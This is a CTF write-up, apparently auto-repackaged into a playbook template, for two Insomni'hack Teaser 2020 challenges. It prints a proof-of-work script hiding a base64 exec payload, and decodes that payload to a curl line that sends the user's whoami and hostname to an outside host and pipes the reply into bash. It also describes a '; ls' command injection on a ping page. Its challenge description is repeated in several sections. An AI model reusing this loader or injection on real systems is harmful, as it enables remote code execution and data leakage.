# Insomni'hack Teaser 2020

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E43E2F9A71DBC57C`
> Repository: jesusgavancho/obsidian
> Original path: writeups/2020/insomnihack/README.md
> Source: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/writeups/2020/insomnihack/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This year we added a Proof of Work to some of our challenges. Just run python pow.py , were target is the value provided by the server and get the flag. nc welcome.insomnihack.ch 1337 pow.py We see that there's a base64 encoded string which is being decode and executed. It sends our username and hostname to {target_ip} and blocks us from getting the flag, even after getting the proof of work. So the solution is to simply comment out that line.

## Concept

This year we added a Proof of Work to some of our challenges. Just run python pow.py , were target is the value provided by the server and get the flag. nc welcome.insomnihack.ch 1337 pow.py We see that there's a base64 encoded string which is being decode and executed. It sends our username and hostname to {target_ip} and blocks us from getting the flag, even after getting the proof of work. So the solution is to simply comment out that line.

## Objective

Reproduce the documented solution for Insomni'hack Teaser 2020 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- welcome 36 pts.
- welcome 36 pts. (command 2)
- welcome 36 pts. (command 3)
- LowDeep 36 pts.

## Tools

curl, netcat, python, file

## Phases

### analysis: welcome 36 pts.

This year we added a Proof of Work to some of our challenges. Just run python pow.py , were target is the value provided by the server and get the flag. nc welcome.insomnihack.ch 1337 pow.py We see that there's a base64 encoded string which is being decode and executed. It sends our username and hostname to {target_ip} and blocks us from getting the flag, even after getting the proof of work. So the solution is to simply comment out that line.

```text
#!/usr/bin/python3

import base64
import hashlib
import os
import sys 

target = sys.argv[1]
i = 0 

def pow():
    global i, target
    while True:
        m = hashlib.md5()
        m.update(str(i).encode())
        h = m.hexdigest()
        if h[:6] == target:
            exec(base64.b64decode('Z2xvYmFsIGk7aSs9MTMzNzt4PW9zLm5hbWU7eCs9Ii8kKHdob2FtaSlAJChob3N0bmFtZSl8YmFzaCJpZiB4IT0ibnQiZWxzZSIvJVVTRVJOQU1FJUAlVVNFUkRPTUFJTiUiO29zLnN5c3RlbSgiY3VybCAtTnMgMzQuNjUuMTg3LjE0MS8iK3gp'))
            print(i)
            exit(0)
        i += 1

if __name__ == '__main__':
    pow()
```

**Expected:** We see that there's a base64 encoded string which is being decode and executed.

### analysis: welcome 36 pts. (command 2)

This year we added a Proof of Work to some of our challenges. Just run python pow.py , were target is the value provided by the server and get the flag. nc welcome.insomnihack.ch 1337 pow.py We see that there's a base64 encoded string which is being decode and executed. It sends our username and hostname to {target_ip} and blocks us from getting the flag, even after getting the proof of work. So the solution is to simply comment out that line.

```bash
echo Z2xvYmFsIGk7aSs9MTMzNzt4PW9zLm5hbWU7eCs9Ii8kKHdob2FtaSlAJChob3N0bmFtZSl8YmFzaCJpZiB4IT0ibnQiZWxzZSIvJVVTRVJOQU1FJUAlVVNFUkRPTUFJTiUiO29zLnN5c3RlbSgiY3VybCAtTnMgMzQuNjUuMTg3LjE0MS8iK3gp | base64 -d
global i;i+=1337;x=os.name;x+="/$(whoami)@$(hostname)|bash"if x!="nt"else"/%USERNAME%@%USERDOMAIN%";os.system("curl -Ns {target_ip}/"+x)
```

**Expected:** We see that there's a base64 encoded string which is being decode and executed.

### analysis: welcome 36 pts. (command 3)

This year we added a Proof of Work to some of our challenges. Just run python pow.py , were target is the value provided by the server and get the flag. nc welcome.insomnihack.ch 1337 pow.py We see that there's a base64 encoded string which is being decode and executed. It sends our username and hostname to {target_ip} and blocks us from getting the flag, even after getting the proof of work. So the solution is to simply comment out that line.

```python
$ python pow.py f49122
7319391
```

**Expected:** We see that there's a base64 encoded string which is being decode and executed.

### analysis: LowDeep 36 pts.

Try out our new ping platform: lowdeep.insomnihack.ch/ The websites asks us to provide an IP address to ping. Instead of providing an IP address if we provide ; ls we get the list of files in the current directory. One of the files is print-flag. Downloading and running that file gives us the flag.

```bash
./print-flag
<REDACTED_FLAG>
```

**Expected:** gives us the flag.

## Source

- Repository: `jesusgavancho/obsidian`
- Path: `writeups/2020/insomnihack/README.md`
- Commit: `74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc`
- URL: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/writeups/2020/insomnihack/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
